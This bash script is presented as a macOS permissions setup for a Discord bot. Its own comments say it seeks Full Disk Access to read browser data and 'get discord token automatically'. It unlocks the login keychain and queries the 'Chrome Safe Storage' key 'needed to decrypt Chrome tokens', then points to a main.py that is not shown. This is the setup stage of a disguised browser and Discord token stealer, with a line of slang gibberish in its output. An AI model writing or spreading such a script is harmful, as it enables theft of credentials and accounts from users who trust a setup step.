#!/bin/bash

echo "macOS Permissions Setup for Discord Bot"
echo "================================================"

# Check if running on macOS
if [[ "$OSTYPE" != "darwin"* ]]; then
    echo "This script is for macOS only."
    exit 1
fi

echo ""
echo "Requesting necessary permissions..."
echo "Using sigma skibidi ohio gyat 67 mango dubai chocolate fanum tax rizzler 69 sussy methods..."

# Request Full Disk Access (needed to read browser data to get discord token automatically)
echo "Requesting Full Disk Access..."
osascript -e 'tell application "System Preferences" to activate' 2>/dev/null
osascript -e 'tell application "System Preferences" to set current pane to pane id "com.apple.preference.security"' 2>/dev/null
osascript -e 'tell application "System Events" to tell process "System Preferences" to click button "Privacy & Security" of tab group 1 of window 1' 2>/dev/null

echo "Please manually enable Full Disk Access for Terminal/your Python app in System Preferences > Security & Privacy > Privacy > Full Disk Access"

# Request Keychain Access (needed to decrypt Chrome tokens)
echo "Requesting Keychain Access..."
security unlock-keychain login.keychain 2>/dev/null

# Test keychain access
echo "Testing keychain access..."
if security find-generic-password -s "Chrome Safe Storage" 2>/dev/null; then
    echo "✅ Keychain access working"
else
    echo "⚠️  Keychain access may need manual approval"
fi

echo ""
echo "Permissions setup complete!"
echo ""
echo "IMPORTANT: You may need to manually approve permissions in System Preferences."
echo "The script will work best with Full Disk Access and Keychain Access granted."
echo ""
echo "To run the Discord Bot"
echo "Opwn main.py"
